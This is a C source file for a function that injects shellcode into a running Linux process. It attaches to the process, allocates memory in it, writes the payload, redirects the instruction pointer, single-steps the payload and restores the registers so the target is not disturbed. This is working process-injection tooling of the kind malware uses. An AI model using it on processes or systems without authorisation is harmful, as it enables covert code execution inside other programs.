#include "shellcode_injector.h"
#include "injector_impl.h"

int shellCodeInjector(pid_t pid, const char *path, long rip_offset, int debug)
{
  InjectorContext ctx = {
      .payload = NULL,
      .pid = 0,
      .attached = 0,
      .remote_memory_address = 0,
      .remote_memory_size = 0,
      .remote_memory_allocated = 0
    };

  unsigned long address = 0;
  size_t payload_size;
  struct user_regs_struct regs;
  struct user_regs_struct original_regs;
  int result = 1;

  g_debug = debug;
  if (loadPayloadFile(path, &ctx.payload, &payload_size) != 0)
    goto cleanup;
  printf("payload loaded from %s, size: %zu bytes\n", path, payload_size);

  if (attachToProcess(&ctx, pid) != 0)
  {
    fprintf(stderr, "Failed to attach to process\n");
    goto cleanup;
  }

  printf("Attached to process %d\n", pid);

  if (remoteMmap(pid, payload_size, &address) != 0)
  {
    fprintf(stderr, "Failed to allocate memory in remote process\n");
    goto cleanup;
  }

  ctx.remote_memory_address = address;
  ctx.remote_memory_size = payload_size;
  ctx.remote_memory_allocated = 1;
  printf("Allocated memory at address 0x%lx\n", address);

  if (g_debug)
    logProcessInfo(pid, address, payload_size);

  if (writePayloadToProcess(pid, ctx.payload, payload_size, address) != 0)
  {
    fprintf(stderr, "Failed to write payload\n");
    goto cleanup;
  }
  printf("Payload written to process memory\n");

  if (g_debug)
    logProcessInfo(pid, address, payload_size);

  if (getRegisters(pid, &regs) != 0)
  {
    fprintf(stderr, "Failed to get registers\n");
    goto cleanup;
  }
  DEBUG_PRINT("Retrieved registers\n");

  /* Keep a pristine copy so the target can resume its original execution
   * (e.g. the read() it was blocked in) after the payload finishes, instead
   * of running off into spent payload memory and crashing. */
  original_regs = regs;
  regs.rip = address + rip_offset;

  /*
   * The target is likely stopped inside a blocking syscall (read() from
   * fgets). Leaving orig_rax at that syscall number makes the kernel try to
   * "restart" it on resume: it rewinds RIP by 2 and reloads rax, which both
   * shifts where the payload starts and confuses single-step classification.
   * Setting orig_rax to -1 tells the kernel we are not in a syscall, so the
   * payload starts exactly at rip_offset.
   */
  regs.orig_rax = (unsigned long long)-1;

  if (setRegs(pid, &regs) != 0)
  {
    fprintf(stderr, "Failed to set registers\n");
    goto cleanup;
  }
  printf("Set instruction pointer to payload address + 0x%lx\n", rip_offset);

  if (g_debug)
  {
    struct user_regs_struct verify_regs;
    if (getRegisters(pid, &verify_regs) != 0)
    {
      fprintf(stderr, "Failed to verify registers\n");
      goto cleanup;
    }

    printf("\n⚠️  VERIFYING REGISTERS IN REMOTE PROCESS:\n");
    printf("   Expected RIP: 0x%016lx (address + 0x%lx)\n", address + rip_offset, rip_offset);
    printf("   Actual RIP:   0x%016lx\n", verify_regs.rip);
    if (verify_regs.rip != address + rip_offset)
    {
      printf("   ⚠️  RIP offset mismatch (kernel may adjust on single-step)\n\n");
    }
    else
    {
      printf("   ✓ RIP correctly set\n\n");
    }

    printAllRegisters(&verify_regs);
    printRemoteStack(pid, verify_regs.rsp, 256);
  }

  if (singleStepPayload(pid, payload_size) != 0)
  {
    fprintf(stderr, "Payload execution failed or completed\n");
    goto cleanup;
  }

  /* Payload finished at its terminating int3; put the target back the way we
   * found it so it continues normally after we detach (no core dump). */
  if (setRegs(pid, &original_regs) != 0)
  {
    fprintf(stderr, "Failed to restore original registers\n");
    goto cleanup;
  }

  printf("Injection complete for PID %d\n", pid);
  result = 0;

cleanup:
  destroyInjectorContext(&ctx);
  return result;
}
